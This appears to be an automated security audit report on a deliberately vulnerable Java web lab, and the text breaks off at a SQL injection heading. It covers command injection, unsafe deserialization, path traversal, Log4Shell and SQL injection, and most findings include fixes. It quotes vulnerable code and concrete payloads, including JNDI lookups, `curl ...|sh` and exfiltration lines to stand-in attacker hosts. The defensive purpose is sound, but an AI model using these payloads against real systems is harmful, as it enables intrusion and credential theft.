
## src/main/java/org/joychou/RMI/Server.java

### [CRITICAL] Unauthenticated RMI registry allows remote deserialization of arbitrary objects (RCE)
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-502
- **Evidence**:
```java
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: `LocateRegistry.createRegistry(1099)` starts a Java RMI registry bound to **all network interfaces** with **no authentication, no authorization and no TLS**. The registry's `bind()`/`rebind()` methods deserialize the `Remote` object supplied by the client. Any attacker who can reach TCP/1099 can call `registry.rebind("x", maliciousStub)` and deliver a serialized Java gadget chain (e.g. via `ysoserial` CommonsCollections/Spring payloads) inside the `Remote` object; the registry unmarshals it inside the server JVM and executes it with the privileges of the server process → full remote code execution. In addition, the exported `Hello` stub is published in this same open registry, so any host can look it up and invoke `sayHello()` on the server's `UnicastRemoteObject` without any credential check. The registry must never be exposed to untrusted networks; it should be bound to localhost or protected with an `RMIServerSocketFactory`/`RMIClientSocketFactory` that enforces authentication and encryption (e.g. SSL), and the registry should be created with `createRegistry(1099, sslServerSocketFactory, sslClientSocketFactory)`.

### [HIGH] Remote class loading from attacker-controlled codebase URL (RMI dynamic class loading)
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-470
- **Evidence**:
```java
Server obj = new Server();
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The stub is exported with an anonymous port (`0`) and bound into the registry, so the registry hands out a `java.rmi.server.RemoteObjectInvocationHandler` stub whose marshalled form carries the server's codebase URL. When a client (or an attacker acting as one) resolves that stub, the RMI runtime will fetch and load classes from the URL advertised in the marshalled `UnicastRef`, and the registry itself will also load classes named in the deserialization stream from a remote `http://`/`file://` location if they are not present locally. An attacker who can influence the marshalled stream (or who simply points the client at a malicious registry) can therefore have the server/JVM load and instantiate arbitrary remote classes — the classic "JRMP client/registry attack" leading to RCE. This behaviour is only disabled by setting the system property `java.rmi.server.useCodebaseOnly=true` and by using `java.rmi.server.hostname` pinned to a trusted value; neither is done here.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {

    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    return WebUtils.convertStreamToString(process.getInputStream());
}
```
- **Explanation**: The untrusted `filepath` request parameter is concatenated directly into a command string that is handed to `sh -c`. Because the argument is executed by a shell, shell metacharacters are interpreted: `GET /codeinject?filepath=/tmp;cat /etc/passwd` (or `$(id)`, `` `id` ``, `|`, `&&`, newlines via `%0a`) runs arbitrary commands as the application user. The endpoint is a public `@GetMapping` with no authentication/authorization shown, so any remote user can achieve full remote code execution on the host, and the command output is streamed back in the HTTP response, enabling immediate data exfiltration (file read, credential theft, reverse shell).

### [CRITICAL] OS Command Injection via `Host` request header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Explanation**: The `Host` header (fully attacker-controlled, and not restricted by the servlet container in all setups) is concatenated into `sh -c "curl " + host`. A request such as `Host: hacked by joychou;cat /etc/passwd` injects shell operators and executes arbitrary commands. The output of the injected command is returned in the response body, giving an unauthenticated remote attacker command execution and information disclosure. This also constitutes a secondary SSRF primitive, since the attacker controls the URL passed to `curl` (e.g. `Host: 127.0.0.1:8080/actuator`), allowing requests to internal services from the server.
- **Evidence**:
```java
@GetMapping("/codeinject/host")
public String codeInjectHost(HttpServletRequest request) throws IOException {

    String host = request.getHeader("host");
    logger.info(host);
    String[] cmdList = new String[]{"sh", "-c", "curl " + host};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    return WebUtils.convertStreamToString(process.getInputStream());
}
```

### [MEDIUM] Command Injection relying on a blacklist-style filter (`cmdFilter`)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:53-57`
- **CWE**: CWE-78
- **Explanation**: This endpoint is safe only if `SecurityUtil.cmdFilter()` is a strict allow-list validator that rejects every non-filename character. The vulnerable pattern remains: user input is concatenated into a shell command string and executed with `sh -c`, so any weakness in the filter (blacklisting `;`, `&`, `|`, `` ` ``, `$(` but not newline `%0a`, IFS tricks, glob expansion, or argument-injection payloads such as `--preserve-root`) yields the same command injection. The safe fix is to stop invoking a shell entirely: use `new ProcessBuilder("ls", "-la", filepath)` with a validated path (canonicalized and checked against an allowed base directory), and apply the same treatment to the other two endpoints.
- **Evidence**:
```java
@GetMapping("/codeinject/sec")
public String codeInjectSec(String filepath) throws IOException {
    String filterFilePath = SecurityUtil.cmdFilter(filepath);
    if (null == filterFilePath) {
        return "Bad boy. I got u.";
    }
    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    return WebUtils.convertStreamToString(process.getInputStream());
}
```

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected `Origin` header combined with `Access-Control-Allow-Credentials: true` (CORS misconfiguration)
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
    @GetMapping("/vuln/origin")
    public String vuls1(HttpServletRequest request, HttpServletResponse response) {
        String origin = request.getHeader("origin");
        response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
        response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
        return info;
    }
```
- **Explanation**: The endpoint echoes back whatever `Origin` the client sends and additionally advertises that credentialed (cookie/`Authorization`-bearing) cross-origin requests are allowed. There is no whitelist check of any kind. A malicious page at `https://evil.example` can issue `fetch('http://target/cors/vuln/origin', {credentials:'include'})`; the browser will attach the victim's session cookie, and because the response carries `Access-Control-Allow-Origin: https://evil.example` plus `Access-Control-Allow-Credentials: true`, the attacker's script is allowed to read the response body. This defeats the Same-Origin Policy entirely for every authenticated user of the application and, given the same pattern is used elsewhere in the controller, allows full account/session data exfiltration from any endpoint that is protected only by CORS. The fix is to validate the origin against a strict allow-list (as done in `/cors/sec/checkOrigin`) and only then emit the header.

### [LOW] Wildcard `Access-Control-Allow-Origin: *` allows any site to read the response
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
    @GetMapping("/vuln/setHeader")
    public String vuls2(HttpServletResponse response) {
        // 后端设置Access-Control-Allow-Origin为*的情况下，跨域的时候前端如果设置withCredentials为true会异常
        response.setHeader("Access-Control-Allow-Origin", "*");
        return info;
    }
```
- **Explanation**: The server unconditionally returns `Access-Control-Allow-Origin: *` for this endpoint, so any web origin can read the response via XHR/fetch without any pre-flight restriction. While the browser refuses to send cookies with a wildcard ACAO, the response body is still readable by arbitrary third-party sites, and any bearer token or data returned by the handler is exposed to any origin. If this pattern is copied to endpoints that return user-specific or sensitive data, it becomes a direct information-disclosure issue. The origin should be validated against an allow-list rather than wildcarded.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Java Deserialization of Untrusted Cookie Data (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
in.close();
```
- **Explanation**: The `rememberMe` cookie value is fully attacker-controlled and is Base64-decoded and passed straight into `ObjectInputStream.readObject()` with no class filtering, no signature/HMAC verification, and no allow-list. An attacker can craft a serialized gadget-chain payload (e.g. `ysoserial` CommonsCollections, as the class comment itself demonstrates) and set it as the `rememberMe` cookie to trigger arbitrary code execution on the server with the privileges of the application. The endpoint is unauthenticated and reachable via a simple GET request.

### [CRITICAL] Unsafe Jackson Polymorphic Deserialization (enableDefaultTyping) with User-Controlled Input
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
    mapper.writeValueAsString(obj);
```
- **Explanation**: `enableDefaultTyping()` makes Jackson honor the `@class` / wrapper-array type identifiers embedded in the JSON, so the attacker-supplied `payload` request parameter can specify an arbitrary class to instantiate. Combined with gadget classes present on the classpath (the commented-out payload references `org.jsecurity.realm.jndi.JndiRealmFactory` with a JNDI URL pointing to an attacker-controlled LDAP server), this allows JNDI/LDAP injection and remote code execution. `enableDefaultTyping()` is deprecated precisely because of this risk; it should be replaced with `activateDefaultTyping(..., PolymorphicTypeValidator)` using a strict allow-list, or the endpoint should be removed.

### [MEDIUM] Blacklist-Based Deserialization Filter Is a Bypassable Mitigation
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
in.close();
} catch (InvalidClassException e) {
    logger.info(e.toString());
    return e.toString();
}
```
- **Explanation**: The "secured" variant relies on a class-name blacklist (`AntObjectInputStream`) rather than an allow-list or cryptographic integrity check (e.g. HMAC-signed cookie). Blacklists are inherently incomplete: any gadget chain whose classes are not enumerated, or any class that can be loaded via a proxy/array/`HashMap`/`TreeMap` wrapper, bypasses the check. The endpoint also returns the raw exception message to the client, leaking internal class names and implementation details of the filter, which helps an attacker refine a bypass payload. The correct fix is to never deserialize untrusted data (or to verify a MAC before deserializing).

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Fastjson Deserialization of Untrusted Input Enables Remote Code Execution (AutoType / Gadget Chains)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
public String Deserialize(@RequestBody String params) {
    // 如果Content-Type不设置application/json格式，post数据会被url编码
    try {
        // 将post提交的string转换为json
        JSONObject ob = JSON.parseObject(params);
        return ob.get("name").toString();
```
- **Explanation**: The controller takes a fully attacker-controlled request body and hands it directly to `JSON.parseObject()` with no type restrictions, no `ParserConfig`/`safeMode` configuration, and no allow-list of expected `@type` values. Fastjson's `parseObject` honours the `@type` key in the JSON payload and will instantiate arbitrary classes present on the classpath, including the `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` gadget that the file itself ships as a proof-of-concept payload (line 32) — the bytecode executes `Runtime.getRuntime().exec("open -a Calculator")` when the parsed object is used. Because the endpoint is an unauthenticated POST mapping, any remote client can submit:
```
POST /fastjson/deserialize
Content-Type: application/json

{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl","_bytecodes":["..."],"_name":"lightless","_tfactory":{},"_outputProperties":{}}
```
to achieve arbitrary code execution on the server (Fastjson < 1.2.83 autoType is on by default; even in later versions the `SupportNonPublicField`/`TemplatesImpl` bypasses and many `checkAutoType` bypasses remain). The `main()` method in the same file demonstrates that the developers are aware of this exact exploit path, yet the web endpoint still parses untrusted input with the dangerous feature set. Fix: enable Fastjson safe mode (`ParserConfig.getGlobalInstance().setSafeMode(true)`), upgrade to a patched Fastjson version, and/or deserialize into a concrete POJO with `JSON.parseObject(params, MyDto.class)` after disabling autoType.

### [LOW] Raw Exception Details Returned to the Client (Information Disclosure)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```java
    } catch (Exception e) {
        return e.toString();
    }
```
- **Explanation**: Any exception raised while parsing (including the deserialization errors thrown by Fastjson when it rejects or fails on a malicious `@type` payload) is converted to a string and echoed verbatim in the HTTP response body. This leaks internal implementation details — class names, package paths, library versions and stack-trace fragments — to an unauthenticated attacker, which assists in fingerprinting the Fastjson version and refining autoType bypass payloads. It should be replaced with a generic error message and the exception logged server-side.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path Traversal / Arbitrary File Write in unrestricted upload endpoint
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is fully attacker-controlled and is concatenated directly into the target path with no normalization, sanitization or containment check. An attacker can POST a multipart file named `../../home/user/.ssh/authorized_keys` (or `../../../var/lib/tomcat/webapps/ROOT/shell.jsp`) and the file will be written outside `/tmp/` to any path the process can write to. Because this endpoint performs *no* type/content validation at all, arbitrary content (JSP/WAR, cron files, SSH keys, `authorized_keys`) can be planted — leading to remote code execution if the target directory is web-accessible, or full account takeover via SSH key injection. `Files.write` also follows symlinks, so a pre-existing symlink under `/tmp` can be used to redirect the write.

### [HIGH] Path Traversal in picture upload endpoint (bypasses all validation)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
String fileName = multifile.getOriginalFilename();
String Suffix = fileName.substring(fileName.lastIndexOf(".")); // 获取文件后缀名
...
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The suffix/MIME/image-content checks all operate on the *name* and *content*, but the final write still uses the raw `getOriginalFilename()`. A filename such as `../../../../tmp/webshell.jsp%00.jpg` or `../../../opt/app/config/evil.jpg` passes the `.jpg` suffix whitelist and the `ImageIO.read()` content check, yet the file is written outside the intended directory. This yields arbitrary file write (with attacker-controlled image bytes, potentially polyglot files) anywhere on the writable filesystem.

### [MEDIUM] Arbitrary File Deletion via user-controlled path
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:157`
- **CWE**: CWE-73
- **Evidence**:
```java
private void deleteFile(String filePath) {
    File delFile = new File(filePath);
    if(delFile.isFile() && delFile.exists()) {
        if (delFile.delete()) {
```
- **Explanation**: `deleteFile(filePath)` is called with `filePath = UPLOADED_FOLDER + fileName` where `fileName` comes from the attacker. By uploading a file with a traversal name (e.g. `../../important.conf`) and then triggering any validation failure (bad suffix, bad MIME, or non-image content), the controller deletes that arbitrary file. This enables denial of service by removing configuration, lock, or application files.

### [MEDIUM] Insecure temporary file handling in world-writable, predictable location
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:34`
- **CWE**: CWE-377
- **Evidence**:
```java
private static final String UPLOADED_FOLDER = "/tmp/";
...
File convFile = new File(randomFilePath);
boolean ret = convFile.createNewFile();
...
FileOutputStream fos = new FileOutputStream(convFile);
```
- **Explanation**: All uploads (including the final, user-named files) are stored in `/tmp`, a world-writable directory, using attacker-influenced names (`uuid + suffix`, where the UUID is a time-based UUID that is largely predictable/sequential). A local attacker can pre-create a symlink at the predicted path (or at the target original filename) so that `new FileOutputStream(...)` / `Files.write(...)` follows the symlink and overwrites an arbitrary file owned by the application (e.g. `authorized_keys`, cron files, the application's own JAR/config). `createNewFile()` also fails if the file already exists, which is exactly the pre-creation/symlink condition.

### [MEDIUM] Client-controlled MIME blacklist as the only content-type defense
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:113`
- **CWE**: CWE-434
- **Evidence**:
```java
String[] mimeTypeBlackList = {
        "text/html", "text/javascript", "application/javascript",
        "application/ecmascript", "text/xml", "application/xml"
};
for (String blackMimeType : mimeTypeBlackList) {
    if (SecurityUtil.replaceSpecialStr(mimeType).toLowerCase().contains(blackMimeType)) {
```
- **Explanation**: The `Content-Type` header is supplied by the client and is trivially spoofable; a blacklist is inherently incomplete (e.g. `application/xhtml+xml`, `text/html` variants not covered, `image/svg+xml` with embedded script, `application/x-httpd-php`, `text/x-php`). The only real protection is the extension whitelist plus `ImageIO.read()`, but the extension whitelist is checked against the *filename* while the file is later served/stored under that same attacker-chosen name — so any future endpoint that serves `/tmp` content, or a browser that content-sniffs the stored file, can be abused. The MIME check should be replaced by server-side content-type detection and a strict allow-list.

### [LOW] Unhandled exception on filenames without extension (DoS / error disclosure)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:90`
- **CWE**: CWE-248
- **Evidence**:
```java
String Suffix = fileName.substring(fileName.lastIndexOf(".")); // 获取文件后缀名
```
- **Explanation**: If the uploaded filename contains no `.` (e.g. `evil`), `lastIndexOf(".")` returns `-1` and `substring(-1)` throws `StringIndexOutOfBoundsException`, producing an HTTP 500 with a stack trace. The same pattern exists in `convert()` at line 176. A null filename (possible with some clients) additionally causes an NPE. This is a trivial unauthenticated way to trigger error responses and leak stack trace information.

### [LOW] Shared mutable static field causes cross-request file deletion race
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362
- **Evidence**:
```java
private static String randomFilePath = "";
...
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
...
deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is a static field shared by all concurrent requests. Between `convert()` and `deleteFile(randomFilePath)`, another thread's `convert()` overwrites the value, so request A can delete request B's temporary file (or leave its own temp file behind). Under concurrency this causes validation to operate on the wrong file and leaves orphaned files in `/tmp`, and can be abused to make a malicious upload pass or fail validation unpredictably.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Session/JWT cookie missing HttpOnly flag (token theft via XSS)
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT bearer token is stored in the `USER_COOKIE` cookie, but `cookie.setHttpOnly(true)` is never called. Without the HttpOnly attribute the cookie is readable by client-side JavaScript, so any XSS flaw elsewhere in the application (or a malicious/compromised third-party script loaded on the same origin) can simply do `document.cookie` and exfiltrate the full JWT to an attacker-controlled server. Because the token is the entire authentication credential for the `/jwt/getName` and any other JWT-protected endpoint, the attacker can replay it directly in the `Authorization` header and impersonate the victim until the 24-hour expiry. Setting `HttpOnly` (and ideally `SameSite=Strict/Lax`) removes this exfiltration path.

### [LOW] Cookie missing SameSite attribute (CSRF exposure of cookie-authenticated requests)
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1275
- **Explanation**: The `javax.servlet.http.Cookie` API used here cannot set `SameSite`, and no `Set-Cookie` header is written manually with that attribute. The cookie is therefore sent automatically on cross-site requests, which weakens CSRF defenses for any state-changing endpoint that relies on the `USER_COOKIE` token being present. Modern browsers default to `Lax` for cookies without the attribute, but relying on browser defaults is fragile (older browsers send it on all cross-site requests) and the code should explicitly set `SameSite=Strict` (or `Lax`) via a manually constructed `Set-Cookie` header / `ResponseCookie` builder.

## src/main/java/org/joychou/controller/Log4j.java

### [HIGH] Unsanitized user input passed to logger enables Log4Shell JNDI lookup (RCE) and log injection
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-20 (Improper Input Validation) / CWE-117 (Improper Output Neutralization for Logs)
- **Evidence**:
```java
    @RequestMapping(value = "/log4j")
    public String log4j(String token) {
        logger.error(token);
        return token;
    }
```
- **Explanation**: The HTTP request parameter `token` is taken directly from the query string and written to the log with no validation, sanitization, or neutralization of `${...}` lookups. If the deployed `log4j-core` is a version vulnerable to CVE-2021-44228 (2.0-beta9 through 2.14.1; also 2.15.0/2.16.0 partially mitigated but still exploitable via other lookups), an attacker can trigger a remote JNDI lookup simply by requesting:

`GET /log4j?token=${jndi:ldap://attacker.example/a}`

The lookup is performed while formatting the log message, so the attacker-supplied object is instantiated and executed (e.g., via LDAP reference to a remote class/command), giving unauthenticated remote code execution. The comment in the file itself documents the exact PoC payload, confirming the endpoint is reachable with attacker-controlled data. Even on a patched Log4j, the endpoint remains a log-injection/forgery vector: an attacker can inject newlines, fake log levels, or ANSI escape sequences to forge or corrupt log entries (CWE-117), and the raw input is echoed back in the response body. The fix is to upgrade to log4j-core >= 2.17.1 (2.3.2 for the full 2.x branch) and, defense-in-depth, to reject/neutralize `${`, `jndi:`, and control characters in values before logging them.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Unrestricted file read via path traversal (arbitrary file disclosure)
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24`
- **CWE**: CWE-22
- **Evidence**:
```java
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }
...
    private String getImgBase64(String imgFile) throws IOException {
        logger.info("Working directory: " + System.getProperty("user.dir"));
        logger.info("File path: " + imgFile);

        File f = new File(imgFile);
        if (f.exists() && !f.isDirectory()) {
            byte[] data = Files.readAllBytes(Paths.get(imgFile));
            return new String(Base64.encodeBase64(data));
        } else {
            return "File doesn't exist or is not a file.";
        }
    }
```
- **Explanation**: The `/path_traversal/vul` endpoint binds the attacker-controlled `filepath` request parameter directly into `new File(imgFile)` / `Paths.get(imgFile)` with no canonicalization, no base-directory containment check, and no filtering of `..` sequences. A remote unauthenticated attacker can request `GET /path_traversal/vul?filepath=../../../../../etc/passwd` (or absolute paths such as `/etc/shadow`, `/proc/self/environ`, application configuration files, or source/credential files) and receive the file contents Base64-encoded in the HTTP response. The only check is `f.exists() && !f.isDirectory()`, which merely verifies the target exists — it provides no restriction on which file is read. The impact is arbitrary file disclosure of sensitive data (passwords, keys, tokens, DB configuration) from the server filesystem, and since the response is Base64 rather than raw bytes, it also bypasses naive content-type/extension based filtering by proxies and WAFs. Note that the sibling `/path_traversal/sec` endpoint is only protected by `SecurityUtil.pathFilter()`, whose implementation is not part of this file; the `/vul` endpoint has no protection whatsoever and is directly reachable.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via untrusted QLExpress expression evaluation (expression injection)
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:20-29`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection) / CWE-95 (Eval Injection)
- **Evidence**:
```java
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The raw HTTP request body is passed verbatim into `ExpressRunner.execute(...)` with `isCache=false` and no sandboxing (`QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(...)` is never enabled on this path, and no `addSecureMethod` whitelist is applied). QLExpress is a full scripting engine that supports `new` object instantiation, static method calls, and arbitrary method invocation, so an attacker can execute OS commands directly, e.g. a body of:

  `new java.lang.ProcessBuilder(java.util.Arrays.asList("bash","-c","id > /tmp/pwn")).start()`

  or `java.lang.Runtime.getRuntime().exec("curl http://attacker/$(whoami)")`, or use reflection (`''.getClass().getClassLoader()` chains) to reach any class on the classpath. The endpoint is exposed at `/qlexpress/vuln1` with no authentication/authorization shown, so any remote user reaching the controller achieves arbitrary code execution as the application user (full server compromise, credential theft, lateral movement). The result of the expression is even echoed back in the HTTP response, giving a direct command-output oracle.

### [MEDIUM] Security sandbox relies on a mutable global static strategy and is bypassable / not applied to the sibling endpoint
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:31-43`
- **CWE**: CWE-693 (Protection Mechanism Failure) / CWE-1188 (Insecure Default Initialization of Resource)
- **Evidence**:
```java
@RequestMapping("/sec")
public String sec(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
    // Can only call java.lang.String#length()
    QLExpressRunStrategy.addSecureMethod(String.class, "length");
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The "secured" variant does not create an isolated, per-request sandbox: it flips process-wide static flags on `QLExpressRunStrategy` (`setForbidInvokeSecurityRiskMethods` / `addSecureMethod`) that are shared by every `ExpressRunner` in the JVM, including the unsandboxed `vuln1` handler. This is a fragile, deny-by-blacklist design rather than a real sandbox: the protection depends entirely on the completeness of QLExpress's internal "security risk method" blacklist, which has repeatedly been bypassed in published QLExpress RCE write-ups (e.g. via `getClass()`/reflection chains and `new` on non-blacklisted classes such as `java.io.File`, `java.net.URL`/`URLConnection` for SSRF, or `javax.script`/`ScriptEngineManager` for script execution). Any library upgrade, or any other code path that executes an expression before/without these flags being set (as `vuln1` does), silently removes the protection. Additionally, the global static mutation means concurrent requests can observe a partially configured strategy. The endpoint should be removed entirely, or expressions must be evaluated with a strict, per-instance allow-list and no access to `new`/reflection/IO classes.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:30`
- **CWE**: CWE-78
- **Evidence**:
```
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed unmodified to `Runtime.exec()`, which executes an arbitrary operating system command with the privileges of the application process. The endpoint is unauthenticated and reachable via a simple GET request (`/rce/runtime/exec?cmd=id`), allowing full remote code execution, data exfiltration and system compromise.

### [CRITICAL] OS Command Injection via ProcessBuilder `/bin/sh -c`
- **File**: `src/main/java/org/joychou/controller/Rce.java:62`
- **CWE**: CWE-78
- **Evidence**:
```
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        try {
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
```
- **Explanation**: The user-supplied `cmd` string is handed to `/bin/sh -c`, so the full shell grammar (pipes, redirection, `;`, `&&`, command substitution) is available. An attacker can chain commands, e.g. `/rce/ProcessBuilder?cmd=cat%20/etc/passwd;curl%20http://evil/x|sh`, achieving arbitrary command execution and output returned directly in the HTTP response.

### [CRITICAL] Remote Code Execution via GroovyShell evaluation of user input
- **File**: `src/main/java/org/joychou/controller/Rce.java:126`
- **CWE**: CWE-94
- **Evidence**:
```
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
    }
```
- **Explanation**: The `content` parameter is evaluated as arbitrary Groovy source code. Groovy permits direct access to Java APIs, so a request such as `/rce/groovy?content="id".execute()` or `content=Runtime.getRuntime().exec("touch /tmp/pwned")` results in arbitrary code/command execution on the server.

### [CRITICAL] Unsafe YAML Deserialization (arbitrary class instantiation)
- **File**: `src/main/java/org/joychou/controller/Rce.java:110`
- **CWE**: CWE-502
- **Evidence**:
```
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        Yaml y = new Yaml();
        y.load(content);
    }
```
- **Explanation**: `new Yaml()` without a `SafeConstructor` allows YAML tags that instantiate arbitrary Java classes during parsing. A payload such as `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/payload.jar"]]]]` loads a remote class and triggers its static initializer, giving remote code execution. This endpoint is unauthenticated and exposed over GET.

### [HIGH] Remote Script Loading / SSRF leading to code execution (Nashorn `load`)
- **File**: `src/main/java/org/joychou/controller/Rce.java:94`
- **CWE**: CWE-94
- **Evidence**:
```
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
    }
```
- **Explanation**: The attacker controls the URL fetched and executed by the Nashorn engine. The remote script can call `java.lang.Runtime.getRuntime().exec(...)` (as shown in the comment) for full RCE. It is also an SSRF primitive: the server will fetch any `http(s)://` URL, including internal-only services (e.g. `http://169.254.169.254/` cloud metadata), and the URL is interpolated into the script source without escaping, so a `"` in the parameter breaks out of the string literal and injects arbitrary JavaScript.

### [MEDIUM] Information Disclosure via exception messages returned to client
- **File**: `src/main/java/org/joychou/controller/Rce.java:52`
- **CWE**: CWE-209
- **Evidence**:
```
        } catch (Exception e) {
            return e.toString();
        }
```
- **Explanation**: Raw exception messages (including stack details, file paths and command output) are returned in the HTTP response body, aiding reconnaissance for further exploitation of the RCE endpoints.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC `Statement`
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL string executed by `Statement.executeQuery()`. An unauthenticated attacker can send `username=joychou' or '1'='1` to dump all rows of the `users` table, or use `UNION SELECT`/`' or 1=1 --` to bypass the WHERE clause, extract credentials and arbitrary data, or use stacked/time-based payloads (e.g. `' or sleep(5)--`) for blind injection. The endpoint is exposed at `GET /sqli/jdbc/vuln?username=...` with no authentication or input validation, and the response body returns the `password` column of every matched row.

### [CRITICAL] SQL Injection via concatenated `PreparedStatement` (placeholder misuse)
